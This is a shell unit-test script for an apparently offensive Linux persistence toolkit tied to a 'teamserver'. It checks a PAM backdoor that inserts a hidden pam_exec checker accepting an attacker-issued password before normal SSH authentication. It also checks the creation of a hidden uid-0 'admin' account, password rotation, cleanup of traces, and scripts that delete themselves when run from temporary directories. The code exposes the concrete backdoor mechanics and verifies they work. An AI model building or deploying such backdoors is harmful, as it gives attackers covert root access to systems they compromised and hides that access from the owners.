#!/bin/sh
# pambd_test.sh — sandbox unit tests for the PAM dual-password backdoor.
#
# Covers persist_linux.sh do_pam_backdoor + sshd_enable_passwordauth hooks
# (with PERSIST_PAM_NO_SSHD=1, so the real sshd is never touched) and
# cleanup_persistence.sh clean_pam_backdoor. The password is always passed in
# with --pam-pass, exactly the way the teamserver-side pambd-issue flow does.
#
# Every write lands in a sandbox dir via PERSIST_PAM_FILE / PERSIST_CHK_DIR.
# Do NOT run the harness from /tmp or /var/tmp: the scripts delete their own
# copy when invoked from those paths. Run it from a repo/worktree directory.

set -u

SRC_DIR=${1:-.}
PASS=0
FAIL=0

ok()   { PASS=$((PASS + 1)); printf 'ok   - %s\n' "$1"; }
bad()  { FAIL=$((FAIL + 1)); printf 'FAIL - %s\n' "$1"; }
check() {
    if [ "$2" = "$3" ]; then
        ok "$1"
    else
        bad "$1 (got: '$2' want: '$3')"
    fi
}

run_install() {  # run_install SBX TOKEN USER PASSWORD
    env PERSIST_PAM_FILE="$1/pam_sshd" PERSIST_CHK_DIR="$1/chk" \
        PERSIST_PAM_NO_SSHD=1 \
        sh "$SRC_DIR/persist_linux.sh" --method pam --token "$2" \
        --user "${3:-root}" --pam-pass "$4" 2>&1
}

run_install_nopass() {  # run_install_nopass SBX TOKEN USER
    env PERSIST_PAM_FILE="$1/pam_sshd" PERSIST_CHK_DIR="$1/chk" \
        PERSIST_PAM_NO_SSHD=1 \
        sh "$SRC_DIR/persist_linux.sh" --method pam --token "$2" --user "${3:-root}" 2>&1
}

fresh_pam_debian() {  # fresh_pam_debian SBX
    {
        printf '# PAM configuration for the Secure Shell service\n\n'
        printf '# Standard Un*x authentication.\n'
        printf '@include common-auth\n\n'
        printf 'account    required     pam_nologin.so\n\n'
        printf '@include common-account\n'
    } > "$1/pam_sshd"
}

fresh_pam_rhel() {  # fresh_pam_rhel SBX
    {
        printf '#%%PAM-1.0\n'
        printf 'auth       required     pam_sepermit.so\n'
        printf 'auth       substack     password-auth\n'
        printf 'account    required     pam_nologin.so\n'
    } > "$1/pam_sshd"
}

pam_line_at() {  # pam_line_at SBX -> line number of the pam_exec line (0 = absent)
    grep -n 'pambd_chk' "$1/pam_sshd" 2>/dev/null | head -n 1 | cut -d: -f1
}

include_line_at() {  # include_line_at SBX
    grep -nE '^[[:space:]]*(@include[[:space:]]+common-auth|auth[[:space:]]+substack[[:space:]]+password-auth)' "$1/pam_sshd" 2>/dev/null \
        | head -n 1 | cut -d: -f1
}

# ---------------------------------------------------------------- T1 install
SBX=$(mktemp -d "$PWD/pambd-test.XXXXXX")
mkdir -p "$SBX/chk"
fresh_pam_debian "$SBX"
cp -p "$SBX/pam_sshd" "$SBX/pam_sshd.orig"
PW1=aabbccddeeff00112233

OUT=$(run_install "$SBX" abc123 root "$PW1")

printf '%s\n' "$OUT" | grep -q 'pam backdoor installed for root' \
    && ok "T1 install log present" || bad "T1 install log missing"
[ -f "$SBX/chk/.pambd_chk" ] && ok "T1 checker written" || bad "T1 checker missing"
check "T1 checker mode 700" "$(ls -l "$SBX/chk/.pambd_chk" | cut -c1-10)" "-rwx------"
[ ! -e "$SBX/chk/.pambd_rec" ] && ok "T1 no plaintext record on target" || bad "T1 plaintext record exists"

HASH=$(printf '%s' "$PW1" | sha256sum | cut -d' ' -f1)
grep -qF "$HASH" "$SBX/chk/.pambd_chk" && ok "T1 checker embeds sha256(pw)" || bad "T1 checker hash mismatch"
printf '%s' "$PW1" | PAM_USER=root sh "$SBX/chk/.pambd_chk" >/dev/null 2>&1 \
    && ok "T1 checker accepts the issued password" || bad "T1 checker rejects issued password"
grep -qF "token=abc123" "$SBX/chk/.pambd_chk" && ok "T1 checker tagged with token" || bad "T1 checker token missing"

LN=$(pam_line_at "$SBX"); IL=$(include_line_at "$SBX")
check "T1 pam line inserted before common-auth" "$([ -n "$LN" ] && [ "$LN" -lt "$IL" ] && echo y || echo n)" "y"
check "T1 exactly one pam line" "$(grep -c 'pambd_chk' "$SBX/pam_sshd")" "1"
check "T1 inserted line content" "$(grep 'pambd_chk' "$SBX/pam_sshd")" \
    "auth sufficient pam_exec.so quiet expose_authtok $SBX/chk/.pambd_chk"
[ -f "$SBX/pam_sshd.pambd-bak.abc123" ] && ok "T1 pambd backup created" || bad "T1 pambd backup missing"
check "T1 backup equals original" "$(cmp -s "$SBX/pam_sshd.orig" "$SBX/pam_sshd.pambd-bak.abc123" && echo same || echo diff)" "same"

# ------------------------------------------------------------- T2 idempotent
OUT2=$(run_install "$SBX" abc123 root "$PW1")
check "T2 re-run keeps one pam line" "$(grep -c 'pambd_chk' "$SBX/pam_sshd")" "1"
HASH2=$(printf '%s' "$PW1" | sha256sum | cut -d' ' -f1)
grep -qF "$HASH2" "$SBX/chk/.pambd_chk" && ok "T2 re-run keeps hash for same pw" || bad "T2 re-run changed hash"

# ------------------------------------------------ T2b no password -> skip
OUT2B=$(run_install_nopass "$SBX" notok root)
printf '%s\n' "$OUT2B" | grep -q 'no --pam-pass supplied' \
    && ok "T2b no-pass skips with log" || bad "T2b no-pass did not skip cleanly"

# ------------------------------------------------- T3 same token, new pw
PW3=1122334455ff00998877
run_install "$SBX" abc123 root "$PW3" >/dev/null
HASH3=$(printf '%s' "$PW3" | sha256sum | cut -d' ' -f1)
grep -qF "$HASH3" "$SBX/chk/.pambd_chk" && ok "T3 checker rotated to new hash" || bad "T3 checker hash stale"
printf '%s' "$PW1" | PAM_USER=root sh "$SBX/chk/.pambd_chk" >/dev/null 2>&1 \
    && bad "T3 old pw still accepted" || ok "T3 old pw rejected after rotation"
check "T3 still one pam line" "$(grep -c 'pambd_chk' "$SBX/pam_sshd")" "1"
check "T3 one backup only" "$(ls "$SBX"/pam_sshd.pambd-bak.* 2>/dev/null | wc -l | tr -d ' ')" "1"

# ---------------------------------------------------------- T4 checker scope
CHK="$SBX/chk/.pambd_chk"
printf '%s' "$PW3" | PAM_USER=root sh "$CHK" >/dev/null 2>&1 && ok "T4 own user + backdoor pw accepted" || bad "T4 backdoor pw rejected for own user"
printf '%s' "$PW3" | PAM_USER=other sh "$CHK" >/dev/null 2>&1 && bad "T4 backdoor pw accepted for other user" || ok "T4 other user rejected"
printf '%s' "wrongpassword12345" | PAM_USER=root sh "$CHK" >/dev/null 2>&1 && bad "T4 wrong pw accepted" || ok "T4 wrong pw rejected"
printf '' | PAM_USER=root sh "$CHK" >/dev/null 2>&1 && bad "T4 empty stdin accepted" || ok "T4 empty stdin rejected"

# ------------------------------------------------------- T5/T6/T7 pam shapes
fresh_pam_rhel "$SBX"
run_install "$SBX" rheltok root "$PW1" >/dev/null
LN=$(pam_line_at "$SBX"); IL=$(include_line_at "$SBX")
check "T5 rhel: line before substack" "$([ -n "$LN" ] && [ "$LN" -lt "$IL" ] && echo y || echo n)" "y"

printf '#%%PAM-1.0\nauth required pam_unix.so\naccount required pam_unix.so\n' > "$SBX/pam_sshd"
run_install "$SBX" hdrtok root "$PW1" >/dev/null
check "T6 header-only: line at 2" "$(pam_line_at "$SBX")" "2"

printf 'auth required pam_unix.so\naccount required pam_unix.so\n' > "$SBX/pam_sshd"
run_install "$SBX" toptok root "$PW1" >/dev/null
check "T7 no-anchor: line at 1" "$(pam_line_at "$SBX")" "1"

# ----------------------------------------------------------------- T8 dryrun
fresh_pam_debian "$SBX"
cp -p "$SBX/pam_sshd" "$SBX/pam_sshd.pre8"
rm -f "$SBX/chk/.pambd_chk" "$SBX/chk/.pambd_rec"
DRY=$(env PERSIST_PAM_FILE="$SBX/pam_sshd" PERSIST_CHK_DIR="$SBX/chk" \
    PERSIST_PAM_NO_SSHD=1 \
    sh "$SRC_DIR/persist_linux.sh" --method pam --token drytok --user root \
    --pam-pass "$PW1" --dry-run 2>&1)
check "T8 dry-run: pam file untouched" "$(cmp -s "$SBX/pam_sshd" "$SBX/pam_sshd.pre8" && echo same || echo diff)" "same"
[ -e "$SBX/chk/.pambd_chk" ] && bad "T8 dry-run: checker written" || ok "T8 dry-run: no checker"

# ------------------------------------------------------- T9 cleanup restores
fresh_pam_debian "$SBX"
cp -p "$SBX/pam_sshd" "$SBX/pam_sshd.pre9"
run_install "$SBX" clntok root "$PW1" >/dev/null
CL=$(env PERSIST_PAM_FILE="$SBX/pam_sshd" PERSIST_CHK_DIR="$SBX/chk" \
    PERSIST_SSHD_NO_SYSTEMCTL=1 \
    sh "$SRC_DIR/cleanup_persistence.sh" --token clntok 2>&1)
check "T9 cleanup: pam file restored to original" "$(cmp -s "$SBX/pam_sshd" "$SBX/pam_sshd.pre9" && echo same || echo diff)" "same"
[ -e "$SBX/chk/.pambd_chk" ] && bad "T9 cleanup: checker still present" || ok "T9 cleanup: checker removed"
[ -e "$SBX/pam_sshd.pambd-bak.clntok" ] && bad "T9 cleanup: backup left behind" || ok "T9 cleanup: backup consumed"
printf '%s\n' "$CL" | grep -q 'restored' && ok "T9 cleanup logs restore" || bad "T9 cleanup restore log missing"

# ---------------------------------------------- T10 cleanup legacy strip path
fresh_pam_debian "$SBX"
run_install "$SBX" striptok root "$PW1" >/dev/null
rm -f "$SBX/pam_sshd.pambd-bak.striptok"
env PERSIST_PAM_FILE="$SBX/pam_sshd" PERSIST_CHK_DIR="$SBX/chk" \
    PERSIST_SSHD_NO_SYSTEMCTL=1 \
    sh "$SRC_DIR/cleanup_persistence.sh" --token striptok >/dev/null 2>&1
grep -q 'pambd_chk' "$SBX/pam_sshd" && bad "T10 strip: pam line still present" || ok "T10 strip: pam line stripped"

# ------------------------------------------------- T11 method list shows chk
fresh_pam_debian "$SBX"
run_install "$SBX" listtok root "$PW1" >/dev/null
LST=$(env PERSIST_CHK_DIR="$SBX/chk" sh "$SRC_DIR/persist_linux.sh" --method list --token listtok 2>&1)
printf '%s\n' "$LST" | grep -q "$SBX/chk/.pambd_chk" && ok "T11 list reports checker" || bad "T11 list missed checker"

# ------------------------------------------ T12-T18 backdoor user (stubbed)
run_install_bd() {  # run_install_bd SBX TOKEN PASS
    env PERSIST_PAM_FILE="$1/pam_sshd" PERSIST_CHK_DIR="$1/chk" \
        PERSIST_PAM_NO_SSHD=1 PERSIST_BDUSER_STUB=1 \
        PERSIST_PASSWD_FILE="$1/passwd" \
        sh "$SRC_DIR/persist_linux.sh" --method bduser --token "$2" --user root --bd-pass "$3" 2>&1
}

printf 'root:x:0:0:root:/root:/bin/bash\n' > "$SBX/passwd"
OUT12=$(run_install_bd "$SBX" bdtok1 aabbccddeeff00112233)
printf '%s\n' "$OUT12" | grep -q 'STUB useradd -o -u 0 -g 0' && ok "T12 uid-0 useradd" || bad "T12 uid-0 useradd missing"
printf '%s\n' "$OUT12" | grep -q 'usermod -p' && ok "T12 shadow hash set" || bad "T12 usermod -p missing"
printf '%s\n' "$OUT12" | grep -q 'backdoor user installed: admin' && ok "T12 install log" || bad "T12 install log missing"
grep -qF "token=bdtok1" "$SBX/chk/.pambd_user" && ok "T12 metadata token-tagged" || bad "T12 metadata missing"
check "T12 metadata mode 600" "$(ls -l "$SBX/chk/.pambd_user" | cut -c1-10)" "-rw-------"

printf 'root:x:0:0:root:/root:/bin/bash\nadmin:x:0:0:admin:/home/admin:/bin/bash\n' > "$SBX/passwd"
OUT13=$(run_install_bd "$SBX" bdtok1 1122334455ff00998877)
check "T13 no duplicate useradd" "$(printf '%s\n' "$OUT13" | grep -c 'STUB useradd')" "0"
printf '%s\n' "$OUT13" | grep -q 'rotating password' && ok "T13 rotate path" || bad "T13 rotate path missing"
printf 'root:x:0:0:root:/root:/bin/bash\nadmin:x:0:0:realadmin:/home/admin:/bin/bash\n' > "$SBX/passwd"
rm -f "$SBX/chk/.pambd_user"
OUT14=$(run_install_bd "$SBX" bdtok2 aabbccddeeff00112233)
printf '%s\n' "$OUT14" | grep -q 'not ours' && ok "T14 legit admin protected" || bad "T14 legit admin hijacked"
check "T14 no useradd on legit admin" "$(printf '%s\n' "$OUT14" | grep -c 'STUB useradd')" "0"

OUT15=$(env PERSIST_PAM_FILE="$SBX/pam_sshd" PERSIST_CHK_DIR="$SBX/chk" \
    PERSIST_PAM_NO_SSHD=1 PERSIST_BDUSER_STUB=1 \
    sh "$SRC_DIR/persist_linux.sh" --method bduser --token notok --user root 2>&1)
printf '%s\n' "$OUT15" | grep -q 'backdoor user: --bd-pass missing or invalid' \
    && ok "T15 no-pass skips" || bad "T15 no-pass did not skip"

DRYB=$(env PERSIST_PAM_FILE="$SBX/pam_sshd" PERSIST_CHK_DIR="$SBX/chk" \
    PERSIST_PAM_NO_SSHD=1 \
    sh "$SRC_DIR/persist_linux.sh" --method bduser --token drytok --user root \
    --bd-pass aabbccddeeff00112233 --dry-run 2>&1)
printf '%s\n' "$DRYB" | grep -q 'DRY-RUN backdoor user' && ok "T16 bduser dry-run logs" || bad "T16 dry-run log missing"
printf 'root:x:0:0:root:/root:/bin/bash\n' > "$SBX/passwd"
DRY2=$(env PERSIST_PAM_FILE="$SBX/pam_sshd" PERSIST_CHK_DIR="$SBX/chk2" \
    PERSIST_PAM_NO_SSHD=1 \
    sh "$SRC_DIR/persist_linux.sh" --method bduser --token drytok --user root \
    --bd-pass aabbccddeeff00112233 --dry-run 2>&1)
[ -e "$SBX/chk2/.pambd_user" ] && bad "T16 dry-run wrote metadata" || ok "T16 dry-run wrote nothing"

printf 'root:x:0:0:root:/root:/bin/bash\n' > "$SBX/passwd"
run_install_bd "$SBX" bdtok3 aabbccddeeff00112233 >/dev/null
CL2=$(env PERSIST_CHK_DIR="$SBX/chk" PERSIST_SSHD_NO_SYSTEMCTL=1 PERSIST_BDUSER_STUB=1 \
    sh "$SRC_DIR/cleanup_persistence.sh" --token bdtok3 2>&1)
printf '%s\n' "$CL2" | grep -q 'STUB userdel admin' && ok "T17 cleanup removes our admin" || bad "T17 cleanup missed admin"
[ -e "$SBX/chk/.pambd_user" ] && bad "T17 metadata left behind" || ok "T17 metadata removed"

OUT18=$(env PERSIST_CHK_DIR="$SBX/chk" PERSIST_SSHD_NO_SYSTEMCTL=1 \
    sh "$SRC_DIR/cleanup_persistence.sh" --token foreigntok 2>&1)
printf '%s\n' "$OUT18" | grep -q 'userdel admin' && bad "T18 cleanup touched foreign admin" || ok "T18 foreign admin untouched"

rm -rf "$SBX"
printf '\n%d passed, %d failed\n' "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ]
